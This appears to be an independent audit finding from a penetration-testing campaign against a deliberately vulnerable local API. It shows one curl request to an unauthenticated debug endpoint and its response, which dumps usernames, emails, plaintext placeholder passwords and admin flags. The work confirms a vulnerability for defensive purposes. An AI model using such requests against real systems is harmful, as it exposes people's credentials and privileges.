# H2 Independent Audit — excessive-data-exposure on GET /users/v1/_debug

**Auditor method:** independent-subagent (raw HTTP only; no verifier evidence consulted)  
**Campaign:** vampi-20260803-151653  
**Target:** http://localhost:5300  
**Hypothesis:** GET /users/v1/_debug is unauthenticated and returns full internal user records including plaintext passwords and admin flags.

## Reproduction (designed independently)

Success criteria set before the request:
1. Endpoint accepts the request with **no** `Authorization` / cookie / API-key headers.
2. Response is a successful status (2xx).
3. Body includes internal user fields that should not be public: at least plaintext `password` and `admin` flag values.

### Request

```bash
curl -sS -D - "http://localhost:5300/users/v1/_debug"
```

No authentication material was sent.

### Observed response

- **Status:** `HTTP/1.1 200 OK`
- **Server:** Werkzeug/2.2.3 Python/3.11.15
- **Content-Type:** `application/json`
- **Content-Length:** 382

Body (pretty-printed):

```json
{
    "users": [
        {
            "admin": false,
            "email": "mail1@mail.com",
            "password": "pass1",
            "username": "name1"
        },
        {
            "admin": false,
            "email": "mail2@mail.com",
            "password": "pass2",
            "username": "name2"
        },
        {
            "admin": true,
            "email": "admin@mail.com",
            "password": "pass1",
            "username": "admin"
        }
    ]
}
```

## Judgment

All three success criteria met:

| Criterion | Result |
|-----------|--------|
| Unauthenticated access | Yes — bare GET, no auth headers, 200 OK |
| Full internal user records | Yes — username, email, password, admin for every user |
| Plaintext passwords | Yes — e.g. `"password": "pass1"`, `"password": "pass2"` |
| Admin flags exposed | Yes — `"admin": true` for username `admin` |

This is a classic excessive-data-exposure issue: a debug-style listing endpoint returns sensitive fields (credential material and privilege markers) without access control.

## Verdict

**audited-confirmed**
